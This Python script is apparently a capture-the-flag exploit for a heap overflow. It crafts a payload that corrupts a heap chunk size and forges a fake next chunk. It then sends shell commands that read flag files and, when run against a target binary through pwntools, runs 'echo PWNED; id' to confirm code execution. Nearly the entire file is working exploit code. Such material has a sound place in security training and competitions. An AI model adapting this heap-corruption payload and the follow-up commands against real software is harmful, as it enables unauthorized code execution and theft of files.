import os, re, struct, sys, time, select
p64 = lambda x: struct.pack("<Q", x)
# buf_2 chunk size -> 0x109 (usable 0x100); fake next chunk at +0x108 with PREV_INUSE
payload = b"A"*0x18 + p64(0x109) + b"B"*(0x120-0x20) + p64(0x21) + b"\n"
def run_stdio():
    out = sys.stdout.buffer
    out.write(payload); out.flush(); time.sleep(0.5)
    out.write(b"cat /flag.txt; cat flag.txt; cat /home/pwn/flag.txt\n"); out.flush()
    buf = b""
    end = time.time() + 6
    while time.time() < end:
        r, _, _ = select.select([sys.stdin.buffer], [], [], 0.5)
        if r:
            d = os.read(sys.stdin.fileno(), 4096)
            if not d: break
            buf += d
            if re.search(rb"\{[^}]+\}", buf): break
    sys.stderr.write(buf.decode(errors="replace") + "\n")
if __name__ == "__main__":
    if os.environ.get("METIS_TARGET"):
        from pwn import process, context
        context.log_level = "error"
        io = process([os.environ["METIS_TARGET"]])
        io.send(payload); time.sleep(0.5)
        io.sendline(b"echo PWNED; id")
        print(io.recvrepeat(2))
    else:
        run_stdio()
